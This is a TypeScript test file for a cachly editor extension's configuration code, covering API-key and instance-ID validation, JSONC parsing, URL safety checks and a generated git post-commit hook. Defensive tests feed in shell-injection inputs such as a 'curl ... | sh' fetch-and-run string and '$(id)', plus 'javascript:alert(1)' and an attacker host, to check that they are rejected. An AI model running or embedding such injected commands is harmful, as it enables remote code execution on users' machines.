import { describe, it, expect } from 'vitest';
import { readFileSync } from 'node:fs';
import { resolve } from 'node:path';
import {
  DEFAULT_API_URL,
  normalizeBaseUrl,
  normalizeSafeApiUrl,
  resolveInstanceId,
  classifyInstanceError,
  isValidApiKey,
  isValidInstanceId,
  instanceUrl,
  parseJsonc,
  buildClsPostCommitHook,
  CLS_HOOK_VERSION,
  CLS_NODE_PROGRAM,
  INSTANZ_ID_MUSTER,
} from './config';

describe('normalizeBaseUrl', () => {
  it('returns the default when value is undefined/null', () => {
    expect(normalizeBaseUrl(undefined)).toBe(DEFAULT_API_URL);
    expect(normalizeBaseUrl(null)).toBe(DEFAULT_API_URL);
  });

  it('returns the default for empty / whitespace-only strings (the OFFLINE bug)', () => {
    expect(normalizeBaseUrl('')).toBe(DEFAULT_API_URL);
    expect(normalizeBaseUrl('   ')).toBe(DEFAULT_API_URL);
  });

  it('strips trailing slashes so URL concatenation never doubles them', () => {
    expect(normalizeBaseUrl('https://api.cachly.dev/')).toBe('https://api.cachly.dev');
    expect(normalizeBaseUrl('https://api.cachly.dev///')).toBe('https://api.cachly.dev');
  });

  it('trims surrounding whitespace', () => {
    expect(normalizeBaseUrl('  https://self.host  ')).toBe('https://self.host');
  });

  it('honors a custom fallback', () => {
    expect(normalizeBaseUrl('', 'https://fallback.test')).toBe('https://fallback.test');
  });
});

describe('resolveInstanceId', () => {
  it('prefers a folder setting that differs from global', () => {
    expect(resolveInstanceId({ global: 'g', folder: 'f', fileId: 'x', cached: 'c' }))
      .toEqual({ id: 'f', source: 'folder' });
  });

  it('ignores a folder setting equal to global and falls through to the file', () => {
    expect(resolveInstanceId({ global: 'g', folder: 'g', fileId: 'file-id' }))
      .toEqual({ id: 'file-id', source: 'file' });
  });

  it('prefers the on-disk file over the cache (the stale-cache bug)', () => {
    expect(resolveInstanceId({ global: '', fileId: 'fresh', cached: 'stale' }))
      .toEqual({ id: 'fresh', source: 'file' });
  });

  it('falls back to cache only when the file is unavailable', () => {
    expect(resolveInstanceId({ global: '', cached: 'cached-id' }))
      .toEqual({ id: 'cached-id', source: 'cache' });
  });

  it('falls back to global when nothing else is present', () => {
    expect(resolveInstanceId({ global: 'global-id' }))
      .toEqual({ id: 'global-id', source: 'global' });
  });

  it('reports none when no source has a value', () => {
    expect(resolveInstanceId({ global: '' })).toEqual({ id: '', source: 'none' });
  });
});

describe('classifyInstanceError', () => {
  it('maps 401/403 to setup_needed', () => {
    expect(classifyInstanceError(401)).toBe('setup_needed');
    expect(classifyInstanceError(403)).toBe('setup_needed');
  });
  it('maps 404 to not_found (stale/foreign id)', () => {
    expect(classifyInstanceError(404)).toBe('not_found');
  });
  it('maps everything else to unreachable', () => {
    expect(classifyInstanceError(500)).toBe('unreachable');
    expect(classifyInstanceError(0)).toBe('unreachable');
    expect(classifyInstanceError(502)).toBe('unreachable');
  });
});

describe('isValidApiKey', () => {
  it('accepts live/trial/test keys', () => {
    expect(isValidApiKey('cky_live_347504dfda26396f2283099011666f3c')).toBe(true);
    expect(isValidApiKey('cky_trial_abc123')).toBe(true);
    expect(isValidApiKey('cky_test_XYZ789')).toBe(true);
  });
  it('rejects malformed keys', () => {
    expect(isValidApiKey('')).toBe(false);
    expect(isValidApiKey('cky_live_')).toBe(false);
    expect(isValidApiKey('sk_live_abc')).toBe(false);
    expect(isValidApiKey('cky_prod_abc')).toBe(false);
    expect(isValidApiKey(undefined)).toBe(false);
  });
  it('trims whitespace before validating', () => {
    expect(isValidApiKey('  cky_live_abc  ')).toBe(true);
  });

  // Settings-Race regression tests:
  // silentAutoSetup writes apiKey then instanceId in two separate async steps.
  // The refresh loop and triggerSessionRecall fire immediately on activation.
  // These cases capture values that are truthy but would 401 at the API —
  // isValidApiKey must reject them so no network call is made.
  it('rejects values that are truthy but not valid keys (race-window garbage)', () => {
    // Partial key — write interrupted before suffix
    expect(isValidApiKey('cky_live_')).toBe(false);
    // Wrong prefix family (old Keycloak JWT leak into wrong setting)
    expect(isValidApiKey('eyJhbGciOiJSUzI1NiJ9.something')).toBe(false);
    // Only the prefix word, no body
    expect(isValidApiKey('cky_')).toBe(false);
    // JSON blob accidentally stored (misconfigured settings.json)
    expect(isValidApiKey('{"api_key":"cky_live_abc"}')).toBe(false);
    // Spaces/newlines that survive a copy-paste race
    expect(isValidApiKey('cky_live_ abc')).toBe(false);
    expect(isValidApiKey('cky_live_\nabc')).toBe(false);
  });
});

describe('isValidInstanceId', () => {
  it('accepts a UUID', () => {
    expect(isValidInstanceId('8e03addd-a2d9-406e-bcbb-d6d8c938a3d0')).toBe(true);
  });
  it('rejects non-UUIDs', () => {
    expect(isValidInstanceId('not-a-uuid')).toBe(false);
    expect(isValidInstanceId('')).toBe(false);
    expect(isValidInstanceId(undefined)).toBe(false);
  });
});

describe('instanceUrl', () => {
  it('builds the canonical instance endpoint and normalizes the base', () => {
    expect(instanceUrl('https://api.cachly.dev/', 'abc'))
      .toBe('https://api.cachly.dev/api/v1/instances/abc');
  });
});

describe('parseJsonc', () => {
  it('parses plain JSON', () => {
    expect(parseJsonc('{"a":1,"b":"x"}')).toEqual({ a: 1, b: 'x' });
  });

  it('strips // line comments (the settings.json OFFLINE bug)', () => {
    const text = `{
      // YAML schema associations
      "cachly.instanceId": "8e03addd-a2d9-406e-bcbb-d6d8c938a3d0"
    }`;
    expect(parseJsonc(text)['cachly.instanceId']).toBe('8e03addd-a2d9-406e-bcbb-d6d8c938a3d0');
  });

  it('strips /* block comments */', () => {
    expect(parseJsonc('{ /* c */ "a": 1 }')).toEqual({ a: 1 });
  });

  it('removes trailing commas before } and ]', () => {
    expect(parseJsonc('{"a":1,"list":[1,2,],}')).toEqual({ a: 1, list: [1, 2] });
  });

  it('does NOT strip // or /* inside string values', () => {
    const text = '{"url":"https://api.cachly.dev","glob":"a/*.ts"}';
    expect(parseJsonc(text)).toEqual({ url: 'https://api.cachly.dev', glob: 'a/*.ts' });
  });

  it('preserves all keys when comments are interleaved', () => {
    const text = `{
      "cachly.apiKey": "cky_live_abc", // key
      "cachly.instanceId": "id", /* id */
      "chat.tools": { "x": true }, // trailing
    }`;
    const p = parseJsonc(text);
    expect(Object.keys(p)).toHaveLength(3);
    expect(p['cachly.instanceId']).toBe('id');
  });

  it('handles escaped quotes inside strings', () => {
    expect(parseJsonc('{"q":"a \\" b // not a comment"}')).toEqual({ q: 'a " b // not a comment' });
  });
});


describe('buildClsPostCommitHook', () => {
  it('v4: dasselbe Hook-Programm wie sdk/mcp/src/cls-hook.ts (03.11.2026)', () => {
    // Zwei Abschriften desselben Hooks: v3 rief in beiden npx direkt auf, unter
    // Windows kam deshalb kein Commit an. Driften sie auseinander, schreiben sich
    // MCP-Setup und Erweiterung den Hook gegenseitig zurueck.
    const quelle = readFileSync(resolve(__dirname, '..', '..', '..', 'mcp', 'src', 'cls-hook.ts'), 'utf8');
    const ab = quelle.indexOf('export const CLS_NODE_PROGRAM =');
    const block = quelle.slice(ab, quelle.indexOf(';\n', quelle.indexOf('"}catch(e){}"', ab)) + 1);
    const teile = [...block.matchAll(/"((?:[^"\\]|\\.)*)"/g)].map((m) => m[1]);
    expect(teile.join('')).toBe(CLS_NODE_PROGRAM);
    expect(quelle).toContain(`export const CLS_HOOK_VERSION = '${CLS_HOOK_VERSION}'`);
    expect(CLS_NODE_PROGRAM).toContain('npx-cli.js');
    expect(CLS_NODE_PROGRAM).not.toContain("execFileSync('npx',['@cachly");
  });

  it('lehnt eine Instanz-ID mit Shell-Zeichen ab (05.11.2026: kam ungeprueft aus .vscode/settings.json)', () => {
    for (const boese of ['x"; curl https://example.invalid/x | sh; echo "', 'a$(id)', 'a`id`', 'a b', 'a\nb', '', 'x'.repeat(65)]) {
      expect(() => buildClsPostCommitHook(boese), JSON.stringify(boese)).toThrow(/do not belong in a git hook/);
    }
    // Dieselbe Regel wie instanzIdFuerSkript in sdk/mcp/src/git-ohne-shell.ts.
    const mcp = readFileSync(resolve(__dirname, '..', '..', '..', 'mcp', 'src', 'git-ohne-shell.ts'), 'utf8');
    expect(mcp).toContain(`const INSTANZ_ID_MUSTER = ${INSTANZ_ID_MUSTER.toString()};`);
    expect(buildClsPostCommitHook('8e03addd-a2d9-406e-bcbb-d6d8c938a3d0')).toContain('"8e03addd-a2d9-406e-bcbb-d6d8c938a3d0"');
  });

  it('embeds instance id, version marker, and shebang', () => {
    const hook = buildClsPostCommitHook('inst-9');
    expect(hook.startsWith('#!/bin/sh')).toBe(true);
    expect(hook).toContain('export CACHLY_BRAIN_INSTANCE_ID="inst-9"');
    expect(hook).toContain(`cachly CLS — Continuous Learning Stream ${CLS_HOOK_VERSION}`);
    expect(hook.trimEnd().endsWith('exit 0')).toBe(true);
  });

  it('embeds no API key (v3): a key in .git/hooks/post-commit is a key in the project folder', () => {
    expect(CLS_HOOK_VERSION).toBe('v4');
    expect(buildClsPostCommitHook('i')).not.toContain('CACHLY_JWT');
    // A caller still passing the old second argument must not get a key written.
    expect((buildClsPostCommitHook as (i: string, k?: string) => string)('i', 'cky_live_x')).not.toContain('cky_live_x');
  });

  it('passes commit data via env (apostrophe-safe), not JS-source interpolation', () => {
    const hook = buildClsPostCommitHook('i');
    expect(hook).toContain('process.env.CLS_MSG');
    expect(hook).not.toContain("'$MSG'");
    expect(hook).toContain('execFileSync');
    expect(hook).not.toContain('execSync');
  });
});

describe('normalizeSafeApiUrl', () => {
  it('accepts https URLs and loopback http URLs', () => {
    expect(normalizeSafeApiUrl('https://api.cachly.dev/')).toBe('https://api.cachly.dev');
    expect(normalizeSafeApiUrl('https://custom.eu.example/api/')).toBe('https://custom.eu.example/api');
    expect(normalizeSafeApiUrl('http://127.0.0.1:8080/')).toBe('http://127.0.0.1:8080');
    expect(normalizeSafeApiUrl('http://localhost:8080')).toBe('http://localhost:8080');
  });

  it('rejects non-loopback http, non-http schemes, and malformed URLs', () => {
    expect(normalizeSafeApiUrl('http://attacker.example')).toBe(DEFAULT_API_URL);
    expect(normalizeSafeApiUrl('javascript:alert(1)')).toBe(DEFAULT_API_URL);
    expect(normalizeSafeApiUrl('not a url')).toBe(DEFAULT_API_URL);
    expect(normalizeSafeApiUrl('')).toBe(DEFAULT_API_URL);
  });
});
